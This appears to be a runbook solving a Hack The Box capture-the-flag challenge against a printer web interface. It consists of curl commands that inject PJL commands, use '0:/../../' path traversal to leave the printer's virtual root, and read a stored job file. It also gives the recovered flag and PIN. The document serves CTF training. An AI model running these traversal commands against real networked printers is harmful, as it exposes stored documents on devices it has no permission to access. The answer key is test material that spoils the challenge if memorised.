# Wander :  Runbook

## Target
- Host: 154.57.164.83
- Port: 31236
- Service: HP LaserJet-style printer web management (ChaiServer) over HTTP

## Objective
Recover the PIN/flag from the printer's managed job store via PJL command injection.

## Prerequisites
- curl (or any HTTP client)
- No authentication required

## Step 1: Confirm PJL endpoint
```bash
curl -s -X POST --data-urlencode 'pjl=@PJL INFO ID' http://154.57.164.83:31236/printer | grep -A2 '<p>'
```
Expected: `HTB Printer`

## Step 2: List root filesystem
```bash
curl -s -X POST --data-urlencode 'pjl=@PJL FSDIRLIST NAME="0:/" ENTRY=1 COUNT=100' \
  http://154.57.164.83:31236/printer | grep -A20 '<p>'
```

## Step 3: Escape the virtual root and list parent
```bash
curl -s -X POST --data-urlencode 'pjl=@PJL FSDIRLIST NAME="0:/../../" ENTRY=1 COUNT=200' \
  http://154.57.164.83:31236/printer | grep -A20 '<p>'
```
Look for `home TYPE=DIR`.

## Step 4: List home/default
```bash
curl -s -X POST --data-urlencode 'pjl=@PJL FSDIRLIST NAME="0:/../../home/default" ENTRY=1 COUNT=200' \
  http://154.57.164.83:31236/printer | grep -A20 '<p>'
```
Look for `readyjob TYPE=FILE`.

## Step 5: Read the job file
```bash
curl -s -X POST --data-urlencode 'pjl=@PJL FSUPLOAD FORMAT:BINARY NAME="0:/../../home/default/readyjob" OFFSET=0 SIZE=1000' \
  http://154.57.164.83:31236/printer | grep -A40 '<p>'
```

## Result
- Flag: `HTB{w4lk_4nd_w0nd3r}`
- PIN (HOLDKEY): `8214`

## Cleanup
None required :  read-only exploitation.
